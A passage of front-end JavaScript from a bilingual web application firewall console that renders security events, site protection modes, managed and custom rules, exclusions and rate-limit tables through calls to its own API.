  renderAttentionList(activity?.coverage || {}, appState.banCount);
  renderInsights();
  renderRecentEvents(activity?.events_available ? activity.recent_events : []);
  const empty = $("#recent-events-empty");
  if (empty && !empty.hidden) {
    empty.textContent = !activity ? pickL("正在读取事件…", "Loading events…")
      : !activity.events_available ? pickL("事件暂不可用，请稍后刷新。", "Events unavailable. Refresh to try again.")
      : pickL("暂无 Web 安全事件。", "No Web security events.");
  }
};

const renderAttentionList = (cov, activeBans) => {
  const container = $("#attention-list");
  if (!container) return;
  container.replaceChildren();
  const action = (text, callback) => {
    const button = document.createElement("button");
    button.type = "button";
    button.className = "ui-btn ui-btn--ghost ui-btn--sm";
    button.textContent = text;
    button.addEventListener("click", callback);
    container.append(button);
  };
  if (stageEnabled("web") && cov.unprotected > 0) {
    action(pickL(cov.unprotected + " 个站点尚未启用防护", cov.unprotected === 1 ? "1 unprotected site" : cov.unprotected + " unprotected sites"), () => {
      appState.entryFilter = { q: "", mode: "skip", page: 1 };
      $("#entry-query").value = "";
      $("#entry-mode-filter").value = appState.entryFilter.mode;
      switchView("scope");
    });
  }
  if (stageEnabled("web") && activeBans > 0) {
    action(pickL(activeBans + " 条临时封禁", activeBans === 1 ? "1 temporary ban" : activeBans + " temporary bans"), () => {
      switchView("rules", { skipFetch: true });
      switchRulesSubtab("ratelimit");
    });
  }
  container.hidden = !container.childElementCount;
};

const renderInsights = () => {
  const container = $("#insight-bars");
  if (!container) return;
  const ov = appState.activity || {};
  const agg = ov.event_aggregations || ov.aggregations || {};
  const dim = appState.insightDim;
  const map = {
    categories: agg.top_categories || ov.top_categories || [],
    rules: agg.top_rules || ov.top_rules || [],
    paths: agg.top_paths || ov.top_paths || [],
    sources: agg.top_sources || ov.top_sources || [],
  };
  const buckets = Array.isArray(map[dim]) ? map[dim].slice(0, 6) : [];
  if (!buckets.length) {
    container.innerHTML = `<div class="waf-inline-empty">${escapeText(pickL("暂无聚合数据", "No aggregation data"))}</div>`;
    return;
  }
  const maxCount = Math.max(1, ...buckets.map((b) => Number(b.count) || 0));
  container.replaceChildren();
  buckets.forEach((b) => {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = "waf-bar-item";
    const displayKey = dim === "categories" ? categoryLabel(b.key) : b.key;
    const pct = Math.max(4, Math.round(((Number(b.count) || 0) / maxCount) * 100));
    btn.innerHTML = `
      <span class="waf-bar-item__head">
        <span class="waf-bar-item__key">${escapeText(displayKey)}</span>
        <span class="waf-bar-item__count">${escapeText(b.count)}</span>
      </span>
      <span class="waf-bar-track"><span class="waf-bar-fill" style="width:${pct}%"></span></span>
    `;
    btn.addEventListener("click", () => {
      if (dim === "categories") jumpToEvents({ category: b.key });
      else if (dim === "rules") jumpToEvents({ rule_id: b.key });
      else if (dim === "paths") jumpToEvents({ path: b.key });
      else if (dim === "sources") jumpToEvents({ source: b.key });
    });
    container.append(btn);
  });
};

const eventBadgeHTML = (event) => {
  const mode = eventMode(event);
  if (mode === "deny") return `<span class="ui-badge ui-badge--danger">${escapeText(pickL("已拦截", "Blocked"))}</span>`;
  if (mode === "observe") return `<span class="ui-badge ui-badge--info">${escapeText(pickL("仅观察", "Observe"))}</span>`;
  return `<span class="ui-badge ui-badge--warning">${escapeText(pickL("检查未完成", "Incomplete"))}</span>`;
};

const renderRecentEvents = (events) => {
  const tbody = $("#recent-events");
  const wrap = $("#recent-events-wrap");
  const empty = $("#recent-events-empty");
  if (!tbody) return;
  tbody.replaceChildren();
  if (!events.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = false;
    return;
  }
  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;
  events.slice(0, 5).forEach((ev) => {
    const tr = document.createElement("tr");
    const ruleText = ev.rule_id
      ? ev.rule_id
      : isLegacyMissingRuleEvent(ev)
        ? pickL("规则 ID 未上报", "Rule ID unreported")
        : reasonLabel(ev.reason, ev);
    const metaParts = [];
    if (ev.category) metaParts.push(categoryLabel(ev.category));
    if (Number(ev.score) > 0) metaParts.push(pickL(`分值 ${ev.score}`, `Score ${ev.score}`));
    tr.innerHTML = `
      <td class="waf-cell-mono waf-cell-time">${escapeText(formatEventTime(ev.created_at))}</td>
      <td>
        <div class="waf-cell-stack">
          <span class="waf-cell-primary"><span class="waf-method-tag">${escapeText(ev.method || "GET")}</span>${escapeText(ev.site || pickL("未标记站点", "Unlabeled Site"))}</span>
          <span class="waf-cell-secondary waf-cell-mono">${escapeText(ev.path || "/")}</span>
        </div>
      </td>
      <td>
        <div class="waf-cell-stack">
          <span class="waf-cell-mono waf-cell-rule">${escapeText(ruleText)}</span>
          ${metaParts.length ? `<span class="waf-cell-secondary">${escapeText(metaParts.join(" · "))}</span>` : ""}
        </div>
      </td>
      <td>${eventBadgeHTML(ev)}</td>
      <td class="ui-table__num"><button type="button" class="ui-btn ui-btn--secondary ui-btn--sm">${escapeText(pickL("详情", "Details"))}</button></td>
    `;
    const btn = $("button", tr);
    if (btn) btn.addEventListener("click", () => openEventDetail(ev));
    tbody.append(tr);
  });
};

// ============================================================================
// Renderers: View 2 — Protected Sites (Scope)
// ============================================================================

const entryStatusInfo = (entry) => {
  if (!entry.enabled) return { tone: "", label: pickL("入口已停用", "Entry Disabled") };
  if (entry.overlay_invalid) return { tone: "danger", label: pickL("防护配置异常", "Config Error") };
  if (!entry.attached) return { tone: "warning", label: pickL("未挂载防护", "Unprotected") };
  if (entry.mode === "off") return { tone: "", label: pickL("已关闭", "Off") };
  if (entry.mode === "deny") return { tone: "success", label: pickL("拦截中", "Blocking") };
  return { tone: "info", label: pickL("仅检测", "Observe") };
};

const overlaySummaryPills = (overlay) => {
  if (!overlay || typeof overlay !== "object") {
    return `<span class="waf-overlay-inherit">${escapeText(pickL("继承全局策略", "Inherits Global"))}</span>`;
  }
  const parts = [];
  if (overlay.profile) parts.push(`<span class="waf-overlay-item waf-overlay-item--accent">${escapeText(profileLabel(overlay.profile))}</span>`);
  if (Number(overlay.anomaly_threshold) > 0) {
    parts.push(`<span class="waf-overlay-item">${escapeText(pickL(`阈值 ${overlay.anomaly_threshold}`, `Threshold ${overlay.anomaly_threshold}`))}</span>`);
  }
  if (Number(overlay.body_inspect_max_bytes) > 0) {
    const bytes = Number(overlay.body_inspect_max_bytes);
    const size = bytes % 1024 ? bytes + " B" : bytes / 1024 + " KiB";
    parts.push(`<span class="waf-overlay-item">${escapeText(pickL("请求体 ", "Body ") + size)}</span>`);
  }
  if (Array.isArray(overlay.disabled_groups) && overlay.disabled_groups.length > 0) {
    parts.push(`<span class="waf-overlay-item waf-overlay-item--warn">${escapeText(pickL(`已停用 ${overlay.disabled_groups.length} 组`, overlay.disabled_groups.length === 1 ? "1 group off" : `${overlay.disabled_groups.length} groups off`))}</span>`);
  }
  if (overlay.block_response && Number(overlay.block_response.status_code) > 0) {
    parts.push(`<span class="waf-overlay-item waf-overlay-item--danger">${escapeText(pickL(`自定义响应 ${overlay.block_response.status_code}`, `Custom ${overlay.block_response.status_code}`))}</span>`);
  }
  if (!parts.length && overlay.mode) return `<span class="waf-overlay-inherit">${escapeText(pickL("仅模式", "Mode only"))}</span>`;
  if (!parts.length) {
    return `<span class="waf-overlay-inherit">${escapeText(pickL("继承全局策略", "Inherits Global"))}</span>`;
  }
  return parts.join('<span class="waf-meta-sep" aria-hidden="true">·</span>');
};

const renderEntries = () => {
  const tbody = $("#entry-list");
  const wrap = $("#entry-table-wrap");
  const empty = $("#entry-empty");
  const meta = $("#entry-total-meta");
  if (!tbody) return;
  tbody.replaceChildren();

  const items = appState.entries;
  const page = appState.entriesPage;
  const count = page.total ?? items.length;
  if (meta) meta.textContent = `${count} ${pickL("个站点", count === 1 ? "site" : "sites")}`;

  if (!items.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = false;
    const desc = $("#entry-empty-desc");
    if (desc) {
      desc.textContent =
        appState.entryFilter.q || appState.entryFilter.mode
          ? "没有符合条件的入口，请调整查询条件。"
          : "先在节点上配置 HTTP 入口，再回到此处管理站点防护模式与覆盖配置。";
    }
    renderPagination($("#entry-pagination"), page, () => {});
    return;
  }

  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;

  items.forEach((entry) => {
    const tr = document.createElement("tr");
    const status = entryStatusInfo(entry);
    const canSwitch = entry.enabled && entry.attached && !entry.overlay_invalid;
    const modes = [["off", pickL("关闭", "Off")], ["observe", pickL("观察", "Observe")], ["deny", pickL("拦截", "Block")]];
    const modePicker = canSwitch
      ? `<div class="ui-segmented" role="group" aria-label="${escapeText(pickL("切换站点防护模式", "Switch site protection mode"))}">
          ${modes.map(([mode, label]) => `<button type="button" class="ui-segmented__btn${entry.mode === mode ? " is-active" : ""}" aria-pressed="${entry.mode === mode}" data-entry-switch="${mode}">${escapeText(label)}</button>`).join("")}
        </div>`
      : `<span class="waf-site-state" data-tone="${status.tone}">${escapeText(status.label)}</span>`;
    tr.innerHTML = `
      <td>
        <div class="waf-cell-stack">
          <span class="waf-cell-primary">${escapeText(entry.frontend_url || `#${entry.rule_ref}`)}</span>
          <span class="waf-cell-secondary waf-cell-mono">${escapeText(`#${entry.rule_ref} · ${entry.backend || pickL("未配置", "Unconfigured")}`)}</span>
        </div>
      </td>
      <td><div class="waf-tag-wrap">${entry.attached ? overlaySummaryPills(entry.overlay) : ""}</div></td>
      <td>${modePicker}</td>
      <td class="ui-table__num">
        ${entry.attached ? `<button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" data-overlay-edit="${escapeText(entry.rule_ref)}">${escapeText(pickL("覆盖配置", "Overrides"))}</button>` : ""}
      </td>
    `;
    $$("[data-entry-switch]", tr).forEach((btn) => {
      btn.addEventListener("click", () => quickSwitchEntryMode(entry, btn.dataset.entrySwitch));
    });
    const ovBtn = $("[data-overlay-edit]", tr);
    if (ovBtn) ovBtn.addEventListener("click", () => openOverlayDrawer(entry));
    tbody.append(tr);
  });

  syncSiteActions();
  renderPagination($("#entry-pagination"), page, (nextPage) => {
    appState.entryFilter.page = nextPage;
    loadEntries();
  });
};

const syncSiteActions = () => {
  const busy = Boolean(appState.entryMutation || appState.writePending || window.WAFIPPanel?.busy);
  const disabled = busy || !appState.overview || appState.overview.access?.can_write === false;
  for (const button of $$("#entries-all-observe, #entries-all-deny, #entry-list button")) {
    button.disabled = button.hasAttribute("data-overlay-edit") ? busy : disabled;
  }
  $("#entry-table-wrap").setAttribute("aria-busy", String(busy));
};

const quickSwitchEntryMode = async (entry, nextMode) => {
  const node = selectedAgentID;
  if (!node || !appState.overview || appState.entryMutation || appState.writePending || appState.overview.access?.can_write === false ||
      (entry && (!appState.entries.includes(entry) || entry.mode === nextMode))) return;
  if (!entry || nextMode === "off") {
    const site = entry?.frontend_url || (entry ? "#" + entry.rule_ref : "");
    const title = entry ? pickL("关闭此站点的 Web 防护？", "Turn off Web protection for this site?")
      : nextMode === "deny" ? pickL("全部切换为拦截？", "Block on all sites?") : pickL("全部切换为观察？", "Observe on all sites?");
    const desc = entry ? pickL(site + " 将停止 Web 检测和观察，IP 控制不受影响。", site + " will skip Web checks. IP controls are unchanged.")
      : pickL("这会修改当前节点所有已挂载且启用的站点，包括筛选结果之外的站点。", "Applies to all enabled, attached sites on this node, including sites outside the current filter.");
    const ok = await confirmAction({ title, desc, acceptLabel: pickL("确认", "Confirm"), danger: true });
    if (!ok || node !== selectedAgentID || appState.entryMutation || (entry && !appState.entries.includes(entry))) return;
  }
  const job = {};
  appState.entryMutation = job;
  syncSiteActions();
  try {
    if (entry) {
      const overlay = buildOverlayPayload({ ...(entry.overlay || {}), mode: nextMode });
      await apiJSON(`api/entries/${encodeURIComponent(entry.rule_ref)}/overlay?agent_id=${encodeURIComponent(node)}`, {
        method: "PUT", body: { agent_id: node, overlay },
      });
    } else {
      await apiJSON("api/entries/mode-all", { method: "POST", body: { agent_id: node, mode: nextMode } });
    }
    if (appState.entryMutation === job) {
      showStatus(pickL("站点防护模式已保存。", "Site mode saved."), "success");
    }
  } catch (err) {
    if (appState.entryMutation === job) showStatus(err.message || "请求失败", "danger");
  } finally {
    // A batch can be interrupted after some sites commit. Reconcile from
    // the host and never replay a write on a dropped connection.
    if (appState.entryMutation === job) {
      await Promise.all([loadEntries(), loadOverview()]);
      if (appState.entryMutation === job) {
        appState.entryMutation = null;
        syncSiteActions();
      }
    }
  }
};

// ============================================================================
// Renderers: View 3 — Rules & Rate Limit
// ============================================================================

const changeManagedMode = async (select, previous, endpoint, success) => {
  const mode = select.value;
  if (mode === previous) return;
  try {
    await apiJSON(endpoint, { method: "PUT", body: { mode } });
    showStatus(success, "success");
  } catch (err) {
    select.value = previous;
    showStatus(err.message || "请求失败", "danger");
    if (err.status && err.status < 500 && err.status !== 409) return;
    // The service may have committed before the response was interrupted.
    cancelRead("managed-rules");
  }
  await loadManagedRules();
};

const renderManagedCategoryGrid = () => {
  const grid = $("#managed-category-grid");
  const clearBtn = $("#managed-clear-cat");
  if (!grid) return;
  const m = appState.managed;
  if (clearBtn) clearBtn.hidden = !m.category;

  const byId = Object.fromEntries((m.categories || []).map((c) => [c.id || c.key, c]));
  grid.replaceChildren();

  CATEGORIES.forEach((cat) => {
    const stats = byId[cat.key] || {};
    const total = stats.total ?? 0;
    const enabled = stats.enabled ?? total;
    const overridden = stats.overridden ?? 0;
    const grpMode = stats.group_override || m.groupOverrides[cat.key]?.mode || "inherit";

    const isOverridden = Boolean(grpMode && grpMode !== "inherit");
    const card = document.createElement("div");
    card.className = `waf-cat-card${m.category === cat.key ? " is-selected" : ""}${isOverridden ? " is-overridden" : ""}`;
    card.dataset.categoryCard = cat.key;
    card.setAttribute("role", "button");
    card.setAttribute("tabindex", "0");
    card.innerHTML = `
      <div class="waf-cat-card__top">
        <span class="waf-cat-name">${escapeText(pickL(cat.zh, cat.en))}</span>
        <span class="waf-cat-count">${total ? `${enabled}/${total}` : "—"}</span>
      </div>
      <div class="waf-cat-footer">
        <select class="ui-select waf-cat-select${isOverridden ? " is-overridden" : ""}" data-group-mode="${escapeText(cat.key)}" aria-label="${escapeText(pickL(cat.zh, cat.en))}">
          <option value="inherit"${grpMode === "inherit" || !grpMode ? " selected" : ""}>${escapeText(pickL("默认", "Default"))}</option>
          <option value="deny"${grpMode === "deny" ? " selected" : ""}>${escapeText(pickL("拦截", "Block"))}</option>
          <option value="observe"${grpMode === "observe" ? " selected" : ""}>${escapeText(pickL("观察", "Observe"))}</option>
          <option value="off"${grpMode === "off" ? " selected" : ""}>${escapeText(pickL("关闭", "Off"))}</option>
        </select>
        ${overridden > 0 ? `<span class="waf-cat-overridden-badge" title="${escapeText(pickL("已覆写规则数", "Overridden rules"))}">${overridden}</span>` : ""}
      </div>
    `;
    const toggleCategory = () => {
      m.category = m.category === cat.key ? "" : cat.key;
      m.page = 1;
      loadManagedRules();
    };
    card.addEventListener("click", (ev) => {
      if (ev.target && ev.target.closest && ev.target.closest("select")) return;
      toggleCategory();
    });
    card.addEventListener("keydown", (ev) => {
      if ((ev.key === "Enter" || ev.key === " ") && ev.target === card) {
        ev.preventDefault();
        toggleCategory();
      }
    });
    const sel = $("select", card);
    if (sel) {
      sel.addEventListener("click", (ev) => ev.stopPropagation());
      sel.addEventListener("change", async (ev) => {
        ev.stopPropagation();
        await changeManagedMode(sel, grpMode, `api/managed-rules/groups/${encodeURIComponent(cat.key)}`, "规则组覆盖已更新。");
      });
    }
    grid.append(card);
  });
};

const renderManagedRulesTable = () => {
  const tbody = $("#managed-list");
  const empty = $("#managed-empty");
  if (!tbody) return;
  const m = appState.managed;
  tbody.replaceChildren();

  if (!m.items.length) {
    if (empty) empty.hidden = false;
    renderPagination($("#managed-pagination"), { page: m.page, page_size: m.pageSize, total: 0 }, () => {});
    return;
  }
  if (empty) empty.hidden = true;

  m.items.forEach((rule) => {
    const tr = document.createElement("tr");
    tr.className = "waf-managed-row";
    const ovMode = rule.override_mode || "inherit";
    const isOverridden = ovMode !== "inherit";
    const ruleName = isEn() ? rule.name_en || rule.id : rule.name_zh || rule.id;
    const targets = Array.isArray(rule.targets) ? rule.targets : [rule.target || "path"];
    const scoreVal = Number(rule.effective_score ?? rule.score ?? 5);
    const scoreClass = scoreVal >= 8 ? "waf-score-num waf-score-num--high" : scoreVal >= 5 ? "waf-score-num waf-score-num--mid" : "waf-score-num";
    tr.innerHTML = `
      <td>
        <button type="button" class="waf-managed-detail-toggle" data-toggle-rule="${escapeText(rule.id)}">
          <span class="waf-cell-primary">${escapeText(ruleName)}</span>
          <span class="waf-cell-secondary waf-cell-mono">${escapeText(rule.id)}</span>
        </button>
      </td>
      <td>
        <span class="waf-cell-meta">${escapeText(categoryLabel(rule.category || rule.group))}<span class="waf-meta-sep" aria-hidden="true">·</span>${escapeText(profileLabel(rule.min_profile))}</span>
      </td>
      <td><span class="waf-cell-mono waf-cell-secondary">${escapeText(targets.join(", "))}</span></td>
      <td><span class="${scoreClass}">${escapeText(scoreVal)}</span></td>
      <td>
        <select class="ui-select waf-cat-select${isOverridden ? " is-overridden" : ""}" data-rule-override="${escapeText(rule.id)}" aria-label="${escapeText(rule.id)}">
          <option value="inherit"${ovMode === "inherit" ? " selected" : ""}>${escapeText(pickL("默认", "Default"))}</option>
          <option value="deny"${ovMode === "deny" ? " selected" : ""}>${escapeText(pickL("拦截", "Block"))}</option>
          <option value="observe"${ovMode === "observe" ? " selected" : ""}>${escapeText(pickL("观察", "Observe"))}</option>
          <option value="off"${ovMode === "off" ? " selected" : ""}>${escapeText(pickL("关闭", "Off"))}</option>
        </select>
      </td>
    `;
    const toggleBtn = $("[data-toggle-rule]", tr);
    if (toggleBtn) {
      toggleBtn.addEventListener("click", () => {
        m.expandedId = m.expandedId === rule.id ? "" : rule.id;
        renderManagedRulesTable();
        syncWriteControls();
      });
    }
    const sel = $("select", tr);
    if (sel) {
      sel.addEventListener("change", async () => {
        await changeManagedMode(sel, ovMode, `api/managed-rules/${encodeURIComponent(rule.id)}`, "内置规则覆写已更新。");
      });
    }
    tbody.append(tr);

    if (m.expandedId === rule.id) {
      const detailTr = document.createElement("tr");
      detailTr.className = "waf-managed-detail-row";
      const desc = isEn() ? rule.desc_en || "" : rule.desc_zh || "";
      detailTr.innerHTML = `
        <td colspan="5">
          <div class="waf-managed-detail-box">
            <span><strong>${escapeText(pickL("说明：", "Description: "))}</strong>${escapeText(desc || "-")}</span>
            <span><strong>${escapeText(pickL("视图：", "View: "))}</strong><span class="waf-code-inline">${escapeText(rule.view || "norm")}</span></span>
            <span><strong>${escapeText(pickL("匹配类型：", "Match: "))}</strong><span class="waf-code-inline">${escapeText(rule.match_kind || "lit")}</span></span>
            <span><strong>${escapeText(pickL("模式：", "Pattern: "))}</strong><span class="waf-code-inline">${escapeText(rule.pattern || rule.needle || "-")}</span></span>
          </div>
        </td>
      `;
      tbody.append(detailTr);
    }
  });

  renderPagination($("#managed-pagination"), { page: m.page, page_size: m.pageSize, total: m.total }, (next) => {
    m.page = next;
    loadManagedRules();
  });
};

const renderRulePillChainHTML = (rule) => {
  const conds = Array.isArray(rule.conditions) ? rule.conditions : [];
  const logic = (rule.logic || "all").toUpperCase();
  const parts = [`<span class="waf-keyword-pill waf-keyword-pill--if">IF</span>`];
  conds.forEach((c, idx) => {
    if (idx > 0) parts.push(`<span class="waf-keyword-pill waf-keyword-pill--logic">${logic === "ANY" ? "OR" : "AND"}</span>`);
    const targetName = c.field === "header" && c.header_name ? `${fieldLabel("header")}[${c.header_name}]` : fieldLabel(c.field);
    const neg = c.negate ? `${pickL("不", "NOT ")}` : "";
    const rawTag = c.raw ? ` [RAW]` : "";
    parts.push(
      `<span class="waf-cond-chip"><span>${escapeText(targetName)}</span><span>${escapeText(neg + opLabel(c.operator))}</span><span class="waf-cond-chip__val">${escapeText(c.value || "")}</span>${rawTag ? `<span>${rawTag}</span>` : ""}</span>`,
    );
  });
  parts.push(`<span class="waf-arrow-sep">→</span>`);
  const tone =
    rule.action === "deny"
      ? "danger"
      : rule.action === "allow_skip"
        ? "success"
        : rule.action === "score"
          ? "warning"
          : "info";
  let actText = actionLabel(rule.action);
  if (rule.action === "score" && rule.score) actText += ` +${rule.score}`;
  if (rule.action === "allow_skip" && Array.isArray(rule.skip_groups) && rule.skip_groups.length) {
    actText += ` (${rule.skip_groups.map(categoryLabel).join(", ")})`;
  }
  parts.push(`<span class="ui-badge ui-badge--${tone} ui-badge--plain">${escapeText(actText)}</span>`);
  return parts.join("");
};

const renderCustomRules = () => {
  const c = appState.custom;
  const tbody = $("#custom-list");
  const wrap = $("#custom-table-wrap");
  const empty = $("#custom-empty");
  if (!tbody) return;

  const used = c.quota?.used ?? c.total;
  const limit = c.quota?.limit ?? 1024;
  if ($("#custom-quota-text")) $("#custom-quota-text").textContent = `${used} / ${limit}`;
  if ($("#custom-quota-fill")) $("#custom-quota-fill").style.width = `${Math.min(100, Math.round((used / Math.max(1, limit)) * 100))}%`;

  tbody.replaceChildren();
  updateBulkBar("custom");
  if (!c.items.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = false;
    renderPagination($("#custom-pagination"), { page: c.page, page_size: c.pageSize, total: 0 }, () => {});
    return;
  }
  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;

  c.items.forEach((rule) => {
    const tr = document.createElement("tr");
    const enabled = rule.enabled !== false;
    tr.innerHTML = `
      <td><input type="checkbox" data-custom-check="${escapeText(rule.id)}" aria-label="${escapeText(rule.id)}" /></td>
      <td>
        <div class="waf-cell-stack">
          <div class="ui-row">
            <span class="waf-mini-pill">P${escapeText(rule.priority ?? 100)}</span>
            <span class="waf-cell-primary">${escapeText(rule.name || rule.id)}</span>
          </div>
          <span class="waf-cell-secondary waf-cell-mono">${escapeText(rule.id)}</span>
        </div>
      </td>
      <td><div class="waf-pill-chain">${renderRulePillChainHTML(rule)}</div></td>
      <td>
        <label class="ui-switch ui-switch--sm">
          <input type="checkbox" class="ui-switch__input" data-custom-toggle="${escapeText(rule.id)}" ${enabled ? "checked" : ""} aria-label="${escapeText(rule.id)}" />
          <span class="ui-switch__track" aria-hidden="true"></span>
        </label>
      </td>
      <td class="ui-table__num">
        <div class="ui-table__actions">
          <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" data-custom-edit>${escapeText(pickL("编辑", "Edit"))}</button>
          <button type="button" class="ui-btn ui-btn--ghost ui-btn--sm" data-custom-del>${escapeText(pickL("删除", "Delete"))}</button>
        </div>
      </td>
    `;
    const cb = $("[data-custom-check]", tr);
    cb.addEventListener("change", () => {
      if (cb.checked) c.selected.add(rule.id);
      else c.selected.delete(rule.id);
      updateBulkBar("custom");
    });
    const sw = $("[data-custom-toggle]", tr);
    sw.addEventListener("change", async () => {
      try {
        await apiJSON(`api/rules/${encodeURIComponent(rule.id)}`, {
          method: "PUT",
          body: { ...rule, enabled: sw.checked },
        });
        showStatus("自定义规则已保存。", "success");
        await loadCustomRules();
      } catch (err) {
        sw.checked = !sw.checked;
        showStatus(err.message || "请求失败", "danger");
      }
    });
    $("[data-custom-edit]", tr).addEventListener("click", () => openCustomRuleDrawer(rule));
    $("[data-custom-del]", tr).addEventListener("click", async () => {
      const ok = await confirmAction({
        title: "删除自定义规则",
        desc: pickL(`确认永久删除自定义规则 ${rule.id}？`, `Permanently delete custom rule ${rule.id}?`),
        acceptLabel: "删除",
        danger: true,
      });
      if (!ok) return;
      try {
        await apiJSON(`api/rules/${encodeURIComponent(rule.id)}`, { method: "DELETE" });
        showStatus("自定义规则已删除。", "success");
        await loadCustomRules();
      } catch (err) {
        showStatus(err.message || "请求失败", "danger");
      }
    });
    tbody.append(tr);
  });

  renderPagination($("#custom-pagination"), { page: c.page, page_size: c.pageSize, total: c.total }, (next) => {
    c.page = next;
    loadCustomRules();
  });
};

const renderExclusions = () => {
  const ex = appState.exclusions;
  const tbody = $("#exclusion-list");
  const wrap = $("#exclusion-table-wrap");
  const empty = $("#exclusion-empty");
  if (!tbody) return;

  const used = ex.quota?.used ?? ex.total;
  const limit = ex.quota?.limit ?? 1024;
  if ($("#exclusion-quota-text")) $("#exclusion-quota-text").textContent = `${used} / ${limit}`;
  if ($("#exclusion-quota-fill")) $("#exclusion-quota-fill").style.width = `${Math.min(100, Math.round((used / Math.max(1, limit)) * 100))}%`;

  tbody.replaceChildren();
  updateBulkBar("exclusion");
  if (!ex.items.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = false;
    renderPagination($("#exclusion-pagination"), { page: ex.page, page_size: ex.pageSize, total: 0 }, () => {});
    return;
  }
  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;

  ex.items.forEach((item) => {
    const tr = document.createElement("tr");
    const enabled = item.enabled !== false;
    const tags = [];
    if (item.entry_id) tags.push(`<span class="waf-mini-pill waf-mini-pill--accent">${escapeText(`${pickL("入口", "Entry")} #${item.entry_id}`)}</span>`);
    if (item.host) tags.push(`<span class="waf-mini-pill">${escapeText(`${pickL("站点", "Host")}: ${item.host}`)}</span>`);
    if (item.method) tags.push(`<span class="waf-mini-pill">${escapeText(item.method)}</span>`);
    if (item.path) tags.push(`<span class="waf-mini-pill waf-cell-mono">${escapeText(`=${item.path}`)}</span>`);
    else if (item.path_prefix) tags.push(`<span class="waf-mini-pill waf-cell-mono">${escapeText(`${item.path_prefix}*`)}</span>`);
    if (item.rule_group) {
      tags.push(`<span class="waf-mini-pill waf-mini-pill--warn">${escapeText(`${pickL("规则组", "Group")}: ${item.rule_group === "*" ? "*" : categoryLabel(item.rule_group)}`)}</span>`);
    }
    if (item.rule_id) {
      tags.push(`<span class="waf-mini-pill waf-mini-pill--danger waf-cell-mono">${escapeText(`${pickL("规则", "Rule")}: ${item.rule_id}`)}</span>`);
    }
    tr.innerHTML = `
      <td><input type="checkbox" data-excl-check="${escapeText(item.id)}" aria-label="${escapeText(item.id)}" /></td>
      <td class="waf-cell-mono">${escapeText(item.id)}</td>
      <td><div class="waf-tag-wrap">${tags.join("") || "-"}</div></td>
      <td>
        <label class="ui-switch ui-switch--sm">
          <input type="checkbox" class="ui-switch__input" data-excl-toggle="${escapeText(item.id)}" ${enabled ? "checked" : ""} aria-label="${escapeText(item.id)}" />
          <span class="ui-switch__track" aria-hidden="true"></span>
        </label>
      </td>
      <td class="ui-table__num">
        <div class="ui-table__actions">
          <button type="button" class="ui-btn ui-btn--secondary ui-btn--sm" data-excl-edit>${escapeText(pickL("编辑", "Edit"))}</button>
          <button type="button" class="ui-btn ui-btn--ghost ui-btn--sm" data-excl-del>${escapeText(pickL("删除", "Delete"))}</button>
        </div>
      </td>
    `;
    const cb = $("[data-excl-check]", tr);
    cb.addEventListener("change", () => {
      if (cb.checked) ex.selected.add(item.id);
      else ex.selected.delete(item.id);
      updateBulkBar("exclusion");
    });
    const sw = $("[data-excl-toggle]", tr);
    sw.addEventListener("change", async () => {
      try {
        await apiJSON(`api/exclusions/${encodeURIComponent(item.id)}`, {
          method: "PUT",
          body: { ...item, enabled: sw.checked },
        });
        showStatus("放行例外已保存。", "success");
        await loadExclusions();
      } catch (err) {
        sw.checked = !sw.checked;
        showStatus(err.message || "请求失败", "danger");
      }
    });
    $("[data-excl-edit]", tr).addEventListener("click", () => openExclusionModal(item));
    $("[data-excl-del]", tr).addEventListener("click", async () => {
      const ok = await confirmAction({
        title: "删除放行例外",
        desc: pickL(`确认删除放行例外 ${item.id}？删除后对应路径/规则将恢复检查。`, `Delete exclusion ${item.id}? Inspection will resume.`),
        acceptLabel: "删除",
        danger: true,
      });
      if (!ok) return;
      try {
        await apiJSON(`api/exclusions/${encodeURIComponent(item.id)}`, { method: "DELETE" });
        showStatus("放行例外已删除。", "success");
        await loadExclusions();
      } catch (err) {
        showStatus(err.message || "请求失败", "danger");
      }
    });
    tbody.append(tr);
  });

  renderPagination($("#exclusion-pagination"), { page: ex.page, page_size: ex.pageSize, total: ex.total }, (next) => {
    ex.page = next;
    loadExclusions();
  });
};

const updateBulkBar = (kind) => {
  const state = kind === "custom" ? appState.custom : appState.exclusions;
  const bar = $(`#${kind}-bulk-bar`);
  const count = $(`#${kind}-bulk-count`);
  const selectAll = $(`#${kind}-select-all`);
  if (bar) bar.hidden = state.selected.size === 0;
  if (count) count.textContent = `已选 ${state.selected.size} 项`;
  if (selectAll) selectAll.checked = state.items.length > 0 && state.selected.size === state.items.length;
};

const renderRateRules = () => {
  const tbody = $("#rate-rules-list");
  const wrap = $("#rate-rules-wrap");
  const empty = $("#rate-rules-empty");
  if (!tbody) return;
  tbody.replaceChildren();
  const items = appState.rateRules.items;
  if (!items.length) {
    if (wrap) wrap.hidden = true;
    if (empty) empty.hidden = false;
    return;
  }
  if (wrap) wrap.hidden = false;
  if (empty) empty.hidden = true;

  items.forEach((rule) => {
    const tr = document.createElement("tr");
    const methods = Array.isArray(rule.methods) && rule.methods.length ? rule.methods : rule.method ? [rule.method] : [];
    const scopePills = [];
    if (rule.entry_id) scopePills.push(`<span class="waf-mini-pill waf-mini-pill--accent">#${escapeText(rule.entry_id)}</span>`);
    if (rule.path_prefix) scopePills.push(`<span class="waf-mini-pill waf-cell-mono">${escapeText(rule.path_prefix)}</span>`);
    if (methods.length) scopePills.push(`<span class="waf-mini-pill">${escapeText(methods.join(", "))}</span>`);
    const quotas = [];
    if (Number(rule.qps) > 0) quotas.push(`${pickL("单源", "Src")}: ${rule.qps}/s (burst ${rule.burst || rule.qps})`);
    if (Number(rule.global_qps) > 0) quotas.push(`${pickL("全局", "Global")}: ${rule.global_qps}/s`);
    const bans = Array.isArray(rule.ban_durations_sec) && rule.ban_durations_sec.length ? rule.ban_durations_sec.map((s) => `${s}s`).join(" → ") : "—";
    tr.innerHTML = `
      <td>
        <div class="waf-cell-stack">
